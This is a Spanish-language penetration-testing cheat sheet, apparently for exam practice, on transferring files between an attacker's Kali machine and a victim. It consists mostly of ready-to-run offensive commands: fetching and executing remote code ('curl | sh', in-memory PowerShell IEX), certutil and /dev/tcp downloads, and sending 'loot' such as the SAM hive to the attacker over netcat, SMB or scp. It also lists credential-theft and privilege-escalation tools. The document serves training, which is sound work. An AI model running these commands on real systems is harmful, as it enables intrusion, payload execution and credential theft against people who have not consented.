# Comandos — Transferencia de archivos

> Mover herramientas a la víctima y loot de vuelta. Variables: `$LHOST` (tu Kali), `$IP` (víctima).

## 🧭 Ruta rápida

1. Monta un servidor en Kali (normalmente **HTTP**; **SMB** para Windows). (sección 0)
2. **Descarga en la víctima** con la herramienta que tenga: Linux `wget`/`curl`; Windows `certutil`/`IWR`/`curl.exe`. (secciones 1-2)
3. Si no hay herramientas de descarga → `/dev/tcp` (Linux) o copia por **SMB**. (secciones 1-2)
4. **Sube loot a Kali** con `nc`, `scp` o el share SMB. (sección 3)
5. ¿Compilar un exploit? → mingw (Windows) o gcc en máquina del mismo tipo. (sección 5)
- **Recuerda (examen):** borra del objetivo lo que descargues y baja solo lo necesario.

---

## 0. Servidor en Kali

```bash
python3 -m http.server 80                                  # HTTP
impacket-smbserver share $(pwd) -smb2support               # SMB (Windows moderno)
impacket-smbserver share $(pwd) -smb2support -user u -password p   # SMB con auth
python3 -m pyftpdlib -p 21 -w                              # FTP con escritura
nc -lvnp 4444 > fichero                                    # receptor netcat
```

## 1. Descargar en la víctima — Linux

```bash
wget http://$LHOST/linpeas.sh -O /tmp/linpeas.sh
curl http://$LHOST/linpeas.sh -o /tmp/linpeas.sh
curl http://$LHOST/x | sh                                  # ejecutar sin tocar disco
# Sin wget/curl (bash puro):
exec 3<>/dev/tcp/$LHOST/80; echo -e "GET /f HTTP/1.0\r\n\r\n" >&3; cat <&3 > f
# scp (si hay SSH)
scp user@$LHOST:/ruta/f .
```

## 2. Descargar en la víctima — Windows

```powershell
# PowerShell
powershell -c "Invoke-WebRequest http://$LHOST/nc.exe -OutFile C:\temp\nc.exe"
powershell -c "(New-Object Net.WebClient).DownloadFile('http://$LHOST/x.exe','C:\temp\x.exe')"
IEX(New-Object Net.WebClient).DownloadString('http://$LHOST/PowerUp.ps1')   # en memoria
# certutil
certutil -urlcache -split -f http://$LHOST/x.exe C:\temp\x.exe
# curl.exe (Windows 10+)
curl http://$LHOST/x.exe -o C:\temp\x.exe
# SMB (desde impacket-smbserver)
copy \\$LHOST\share\x.exe C:\temp\x.exe
\\$LHOST\share\winPEASany.exe                              # ejecutar directo desde el share
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `wget -O` / `curl -o` | *output* | nombre del fichero de salida |
| `certutil -urlcache -split -f` | *force* | descarga un fichero por HTTP en Windows |
| `Invoke-WebRequest -OutFile` | *IWR* | descarga en PowerShell |
| `python3 -m http.server` | *module* | levanta un servidor web rápido en Kali |

## 3. Subir loot a Kali

```bash
# Netcat:  (Kali) nc -lvnp 4444 > salida    (víctima) nc $LHOST 4444 < fichero
# SMB (Windows → Kali):
copy C:\loot\sam.save \\$LHOST\share\
# POST HTTP (con un uploader simple) o scp si hay SSH
scp fichero user@$LHOST:/ruta/
```

## 4. Binarios útiles (qué subir y para qué)

| Herramienta | Para | Dónde en Kali |
|-------------|------|---------------|
| `linpeas.sh` / `winPEASany.exe` | enum privesc | `/usr/share/peass/` |
| `pspy64` | procesos/cron Linux sin privilegios | (github) |
| `nc.exe` | shells en Windows | `/usr/share/windows-resources/binaries/` |
| `PrintSpoofer.exe` / `GodPotato` | privesc por token | (github) |
| `chisel` / `ligolo` agent | túneles/pivoting | (github) |
| `SharpHound` / `mimikatz` | AD / credenciales | (github) |

## 5. Compilar exploits

```bash
# Windows desde Kali (mingw)
x86_64-w64-mingw32-gcc exploit.c -o exploit.exe            # 64-bit
i686-w64-mingw32-gcc  exploit.c -o exploit32.exe           # 32-bit
# Linux (compila en máquina del mismo tipo/arquitectura)
gcc -o exploit exploit.c
gcc -m32 -o exploit exploit.c                              # 32-bit
gcc -pthread dirty.c -o dirty -lcrypt                      # dependencias típicas
```

## Qué llevarte

- [ ] Método de transferencia fiable en ambos sentidos.
- [ ] Herramientas de enum/privesc en la víctima (en un dir escribible: `/tmp`, `C:\temp`).
- [ ] Loot recuperado a Kali y organizado en `loot/`.
